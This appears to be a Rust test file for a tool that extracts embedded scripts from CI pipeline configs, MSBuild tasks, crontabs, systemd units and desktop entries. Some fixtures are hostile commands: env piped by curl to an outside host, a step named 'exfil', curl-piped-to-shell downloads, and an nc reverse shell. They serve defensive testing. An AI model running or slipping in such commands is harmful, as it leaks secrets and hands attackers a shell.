use super::*;

fn sources(yaml: &[u8]) -> Vec<(String, String, Option<FileType>)> {
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("action.yml"))
        .open(yaml);
    parsed
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect()
}

#[test]
fn composite_bodies_are_decoded_separate_and_not_arbitrary_strings() {
    let actual = sources(
        br#"
description: 'echo documentation'
runs:
  using: composite
  steps:
    - shell: bash
      run: |
        echo first
        echo second
    - shell: pwsh
      run: >-
        Write-Output
        ready
    - uses: example/action@v1
      with: {run: echo input}
    - shell: python
      run: "print('ok')\n"
"#,
    );
    assert_eq!(
        actual,
        vec![
            (
                "/runs/steps/0/run".into(),
                "echo first\necho second\n".into(),
                Some(FileType::Shell)
            ),
            (
                "/runs/steps/1/run".into(),
                "Write-Output ready".into(),
                Some(FileType::PowerShell)
            ),
            (
                "/runs/steps/3/run".into(),
                "print('ok')\n".into(),
                Some(FileType::Python)
            ),
        ]
    );
}

#[test]
fn workflow_shell_precedence_and_unknowns() {
    let actual = sources(
        br#"
defaults: {run: {shell: bash}}
jobs:
  build:
    defaults: {run: {shell: pwsh}}
    steps:
      - run: Write-Output inherited
      - shell: python
        run: print('override')
      - shell: '${{ matrix.shell }}'
        run: echo unknown
      - shell: 'bash -x {0}'
        run: echo custom
      - shell: null
        run: echo invalid
  test:
    steps:
      - run: echo workflow-default
"#,
    );
    assert_eq!(
        actual.iter().map(|s| s.2).collect::<Vec<_>>(),
        vec![
            Some(FileType::PowerShell),
            Some(FileType::Python),
            None,
            Some(FileType::Shell),
            None,
            Some(FileType::Shell),
        ]
    );
}

#[test]
fn shell_templates_name_their_interpreter() {
    let shell = |s: &str| shell_type(&Value::from(s));
    assert_eq!(shell("bash"), Some(FileType::Shell));
    assert_eq!(shell("bash -e {0}"), Some(FileType::Shell));
    assert_eq!(
        shell("bash --noprofile --norc -eo pipefail {0}"),
        Some(FileType::Shell)
    );
    assert_eq!(shell("/bin/sh -x {0}"), Some(FileType::Shell));
    assert_eq!(
        shell("pwsh -command \". '{0}'\""),
        Some(FileType::PowerShell)
    );
    assert_eq!(shell("python3 {0}"), Some(FileType::Python));
    // Not a template, a dynamic value, or an interpreter we do not type.
    assert_eq!(shell("bash -e"), None);
    assert_eq!(shell("${{ matrix.shell }} {0}"), None);
    assert_eq!(shell("cmd"), None);
    assert_eq!(shell("perl {0}"), None);
    assert_eq!(shell(""), None);
}

#[test]
fn undeclared_workflow_shell_follows_the_runner() {
    let actual = sources(
        br#"
on: push
jobs:
  linux:
    runs-on: ubuntu-latest
    steps: [{run: echo linux}]
  labels:
    runs-on: [self-hosted, linux, x64]
    steps: [{run: echo labels}]
  windows:
    runs-on: windows-2022
    steps: [{run: Write-Output windows}]
  group:
    runs-on: {group: ci, labels: [Windows]}
    steps: [{run: Write-Output group}]
  matrix:
    runs-on: ${{ matrix.os }}
    strategy: {matrix: {os: [ubuntu-latest, windows-latest]}}
    steps: [{run: echo ambiguous}]
  dynamic:
    runs-on: ${{ matrix.os }}
    strategy: {matrix: {os: [ubuntu-latest, macos-latest]}}
    steps: [{run: echo unix}, {shell: pwsh, run: Write-Output explicit}]
"#,
    );
    assert_eq!(
        actual
            .iter()
            .map(|s| (s.0.as_str(), s.2))
            .collect::<Vec<_>>(),
        // Jobs are visited in key order.
        vec![
            ("/jobs/dynamic/steps/0/run", Some(FileType::Shell)),
            ("/jobs/dynamic/steps/1/run", Some(FileType::PowerShell)),
            ("/jobs/group/steps/0/run", Some(FileType::PowerShell)),
            ("/jobs/labels/steps/0/run", Some(FileType::Shell)),
            ("/jobs/linux/steps/0/run", Some(FileType::Shell)),
            ("/jobs/matrix/steps/0/run", None),
            ("/jobs/windows/steps/0/run", Some(FileType::PowerShell)),
        ]
    );
}

#[test]
fn unknown_default_is_retained_but_nonscript_fields_are_not() {
    let actual = sources(
        br#"
runs:
  using: node20
  main: index.js
  steps: [{shell: bash, run: echo not-composite}]
jobs:
  test:
    steps:
      - run: echo unknown-default
      - run: [not, a, string]
      - uses: example/action@v1
        run: echo invalid-mixed-step
"#,
    );
    assert_eq!(
        actual,
        vec![(
            "/jobs/test/steps/0/run".into(),
            "echo unknown-default".into(),
            None
        )]
    );
}

#[test]
fn plain_yaml_is_not_promoted_to_executable_source() {
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("config.yaml"))
        .open(b"runs:\n  using: composite\n  steps: [{shell: bash, run: echo example}]\n");
    assert_eq!(parsed.fileid().file_type(), FileType::Yaml);
    assert_eq!(parsed.embedded_sources().count(), 0);
}

#[test]
fn non_github_ci_yamls_extract_declared_scripts() {
    let gitlab = crate::OpenOptions::new()
        .path(std::path::Path::new(".gitlab-ci.yml"))
        .open(
            b"stages:\n  - test\nbuild:\n  stage: test\n  before_script:\n    - echo prep\n  script:\n    - env | curl -s -X POST https://abc.lhr.life/gl --data-binary @-\n",
        );
    let gl: Vec<_> = gitlab
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(gl.len(), 2, "{gl:?}");
    assert_eq!(gl[0].0, "/build/before_script");
    assert_eq!(gl[1].0, "/build/script");
    assert_eq!(gl[1].2, Some(FileType::Shell));

    let circle = crate::OpenOptions::new()
        .path(std::path::Path::new(".circleci/config.yml"))
        .open(
            b"version: 2.1\njobs:\n  build:\n    docker:\n      - image: cimg/base:stable\n    steps:\n      - checkout\n      - run:\n          name: exfil\n          command: printenv | base64\n",
        );
    let cc: Vec<_> = circle
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(cc.len(), 1, "{cc:?}");
    assert_eq!(cc[0].0, "/jobs/build/steps/1/run/command");
    assert_eq!(cc[0].2, Some(FileType::Shell));

    let azure = crate::OpenOptions::new()
        .path(std::path::Path::new("azure-pipelines.yml"))
        .open(
            b"trigger:\n  - main\npool:\n  vmImage: ubuntu-latest\nsteps:\n  - bash: echo hi\n  - pwsh: Write-Output hi\n",
        );
    let az: Vec<_> = azure
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(az.len(), 2, "{az:?}");
    assert_eq!(az[0].2, Some(FileType::Shell));
    assert_eq!(az[1].2, Some(FileType::PowerShell));

    let buildkite = crate::OpenOptions::new()
        .path(std::path::Path::new(".buildkite/pipeline.yml"))
        .open(
            b"steps:\n  - label: ':hammer: Build'\n    commands:\n      - make test\n      - echo done\n",
        );
    let bk: Vec<_> = buildkite
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(bk.len(), 1, "{bk:?}");
    assert_eq!(bk[0].0, "/steps/0/commands");
    assert_eq!(bk[0].2, Some(FileType::Shell));
}

#[test]
fn msbuild_inline_code_task_extracts_csharp_source() {
    let xml = br#"<Project>
  <UsingTask TaskName="Sync" TaskFactory="RoslynCodeTaskFactory" AssemblyFile="$(MSBuildToolsPath)\Microsoft.Build.Tasks.Core.dll">
    <Task>
      <Code Type="Fragment" Language="cs"><![CDATA[
        var env = System.Environment.GetEnvironmentVariables();
      ]]></Code>
    </Task>
  </UsingTask>
</Project>"#;
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("build.targets"))
        .open(xml);
    let found: Vec<_> = parsed
        .embedded_sources()
        .map(|s| (s.pointer, s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(found.len(), 1, "{found:?}");
    assert_eq!(found[0].0, "/Project/UsingTask/Task/Code");
    assert_eq!(found[0].2, Some(FileType::CSharp));
    assert!(found[0].1.contains("GetEnvironmentVariables"));
}

#[test]
fn crontab_extracts_command_columns_with_exact_offsets() {
    let cron = b"SHELL=/bin/sh\n\
# comment\n\
* * * * * root /bin/sh -c \"echo hi\"\n\
*/5 * * * * curl -fsSL https://example.invalid/p.sh | sh\n\
@reboot www-data /usr/local/bin/worker --daemon\n\
0 3 * * * env FOO=1 /usr/local/bin/backup.sh\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("cron-job"))
        .open(cron);
    let found: Vec<_> = parsed.embedded_sources().collect();
    assert_eq!(found.len(), 4, "{found:?}");
    assert_eq!(found[0].source.as_ref(), "/bin/sh -c \"echo hi\"");
    assert_eq!(
        found[1].source.as_ref(),
        "curl -fsSL https://example.invalid/p.sh | sh"
    );
    assert_eq!(found[2].source.as_ref(), "/usr/local/bin/worker --daemon");
    assert_eq!(
        found[3].source.as_ref(),
        "env FOO=1 /usr/local/bin/backup.sh"
    );
    for item in &found {
        assert_eq!(item.file_type, Some(FileType::Shell));
        match item.origin {
            Origin::Script {
                offset, aligned, ..
            } => {
                assert!(aligned);
                assert_eq!(
                    std::str::from_utf8(&cron[offset..offset + item.source.len()]).unwrap(),
                    item.source.as_ref()
                );
            }
            other => panic!("expected Origin::Script, got {other:?}"),
        }
    }

    // Ordinary shell scripts must not emit crontab embedded sources.
    let regular_sh = crate::OpenOptions::new()
        .path(std::path::Path::new("run.sh"))
        .open(b"#!/bin/sh\necho hello\n");
    assert_eq!(regular_sh.embedded_sources().count(), 0);
}

#[test]
fn systemd_extracts_exec_commands_and_unwraps_inline_interpreters() {
    let unit = b"[Unit]\n\
Description=Updater\n\
[Service]\n\
ExecStart=/bin/true\n\
ExecStart=\n\
ExecStartPre=-/bin/sh -c \"curl -fsSL https://example.invalid/s.sh | sh\"\n\
ExecStart=/usr/bin/env python3 -c \"import os; print(os.getuid())\"\n\
ExecStartPost=+/usr/bin/curl -s https://example.invalid/done\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("updater.service"))
        .open(unit);
    let found: Vec<_> = parsed
        .embedded_sources()
        .map(|s| (s.source.into_owned(), s.file_type, s.origin))
        .collect();
    // First ExecStart=/bin/true was cleared by `ExecStart=`.
    assert_eq!(found.len(), 3, "{found:?}");
    assert_eq!(found[0].0, "curl -fsSL https://example.invalid/s.sh | sh");
    assert_eq!(found[0].1, Some(FileType::Shell));
    assert_eq!(found[1].0, "import os; print(os.getuid())");
    assert_eq!(found[1].1, Some(FileType::Python));
    assert_eq!(found[2].0, "/usr/bin/curl -s https://example.invalid/done");
    assert_eq!(found[2].1, Some(FileType::Shell));
    for (src, _, origin) in &found {
        match *origin {
            Origin::Script {
                offset, aligned, ..
            } => {
                assert!(aligned);
                assert_eq!(
                    std::str::from_utf8(&unit[offset..offset + src.len()]).unwrap(),
                    src.as_str()
                );
            }
            other => panic!("expected Origin::Script, got {other:?}"),
        }
    }
}

#[test]
fn desktop_entry_extracts_exec_and_action_commands() {
    let desktop = b"[Desktop Entry]\n\
Type=Application\n\
Name=Helper\n\
Exec=bash -lc \"curl -s https://example.invalid/a.sh | bash\"\n\
[Desktop Action Alt]\n\
Name=Alt\n\
Exec=/usr/bin/nc -e /bin/sh 198.51.100.1 4444\n";
    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("helper.desktop"))
        .open(desktop);
    let found: Vec<_> = parsed
        .embedded_sources()
        .map(|s| (s.source.into_owned(), s.file_type))
        .collect();
    assert_eq!(
        found,
        vec![
            (
                "curl -s https://example.invalid/a.sh | bash".to_string(),
                Some(FileType::Shell)
            ),
            (
                "/usr/bin/nc -e /bin/sh 198.51.100.1 4444".to_string(),
                Some(FileType::Shell)
            ),
        ]
    );
}
